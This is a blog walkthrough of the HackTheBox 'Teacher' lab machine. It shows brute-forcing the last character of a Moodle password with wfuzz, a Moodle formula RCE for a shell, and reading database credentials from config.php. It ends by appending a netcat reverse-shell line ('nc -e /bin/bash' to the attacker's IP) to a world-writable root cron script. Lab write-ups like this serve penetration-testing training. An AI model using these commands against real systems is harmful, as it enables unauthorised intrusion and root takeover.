---
title: "Hackthebox Teacher Walkthrough"
description: "Hackthebox Teacher Walkthrough"
date: 2026-12-27 19:33:27 +0530
categories: [Walkthrough]
tags: [hackthebox,Teacher,Walkthrough,Linux]
image :
    path : /assets/img/teacher/banner.png
---

- Teacher is a Linux Medium Level Machine built around Moodle . we recover a partial password from a mislabelled image , brute force the last character , use a Moodle teacher RCE to get a shell , pull database creds for the user , and then abuse a world writable root backup script for root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~]
â””â”€$ nmap -sC -sV -p- 10.10.10.153 --min-rate=4000
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.25 ((Debian))
```

![](/assets/img/teacher/20250701092321.png)

![](/assets/img/teacher/20250701092347.png)

- only port `80` . the site is a school/teacher themed page . browsing the gallery there is a "5.png" that doesn't actually render as an image . pulling it directly , it is really a text file containing a note from Giovanni .

![](/assets/img/teacher/20250701094524.png)

```
Hi Servicedesk,
I forgot the last charachter of my password. The only part I remembered is Th4C00lTheacha.
```

- so we have a username `Giovanni` and almost his whole password , `Th4C00lTheacha` , just missing the last character .

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- there is a Moodle install at `/moodle` . i add `teacher.htb` to my hosts file and take a look . you can even browse some of it as guest .

![](/assets/img/teacher/20250701094933.png)

![](/assets/img/teacher/20250701095052.png)

![](/assets/img/teacher/20250701095316.png)

![](/assets/img/teacher/20250701095303.png)

![](/assets/img/teacher/20250701095443.png)

- to find the missing last character i fuzz the Moodle login with `wfuzz` and a special-characters wordlist , watching for a different response size . the `#` character comes back with a different length , so that is our character .

```
â””â”€$ wfuzz -u http://teacher.htb/moodle/login/index.php -d 'anchor=&username=Giovanni&password=Th4C00lTheachaFUZZ' -w /usr/share/seclists/Fuzzing/special-chars.txt
000000004:   303   ...   453 Ch      "#"
```

```
Giovanni:Th4C00lTheacha#
```

![](/assets/img/teacher/20250701100819.png)

![](/assets/img/teacher/20250701101011.png)

- logged in as a teacher , Moodle 3.4 is vulnerable to a teacher-role RCE through the quiz "calculated question" math formula (`CVE-2018-1133`) . i inject a command into the formula field and catch a reverse shell as `www-data` .

![](/assets/img/teacher/20250701103002.png)

![](/assets/img/teacher/20250701103033.png)

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## <span style="color: DarkSalmon;"><b># Lateral Movement</b></span>
-----

- i run linpeas and read the Moodle `config.php` , which has the database root password .

```
$CFG->dbuser    = 'root';
$CFG->dbpass    = 'Welkom1!';
```

- i log into MariaDB and look at the `mdl_user` table in the moodle database . rather than cracking Giovanni's hash , the easy route is to just overwrite it with a known Moodle hash (or crack it) and log in , then move to the `giovanni` system user .

![](/assets/img/teacher/20250701104045.png)

![](/assets/img/teacher/20250701104307.png)

```
giovanni@teacher:~$ cat user.txt
bd70807c221a062b305bef4bcd7749a3
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- in giovanni's home there is a `work/tmp` folder with files owned by root , so something root is touching it on a schedule . i run `pspy` to watch processes and catch a root cron running `/usr/bin/backup.sh` .

![](/assets/img/teacher/20250701104411.png)

![](/assets/img/teacher/20250701105220.png)

![](/assets/img/teacher/20250701105229.png)

![](/assets/img/teacher/20250701105811.png)

```
www-data@teacher:/var/www/html/moodle/question$ cat /usr/bin/backup.sh
#!/bin/bash
cd /home/giovanni/work;
tar -czvf tmp/backup_courses.tar.gz courses/*;
cd tmp;
tar -xf backup_courses.tar.gz;
chmod 777 * -R;
```

- the script is run by root , and crucially `/usr/bin/backup.sh` is itself world writable . so i just append a reverse shell line to it and wait for the cron to run it as root .

```
giovanni@teacher:~/work/tmp$ echo "nc -e /bin/bash 10.10.14.4 4434" >> /usr/bin/backup.sh
```

```
â””â”€$ nc -nvlp 4434                                               
connect to [10.10.14.4] from (UNKNOWN) [10.10.10.153] 43540
root@teacher:~# cat root.txt
c69f201b8dba2f6671437e2c1237bd89
```

- and we are root . Teacher is a fun box , the "image that is really a text file" trick and the Moodle formula RCE are both nice , and the writable root script is a textbook cron escalation .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
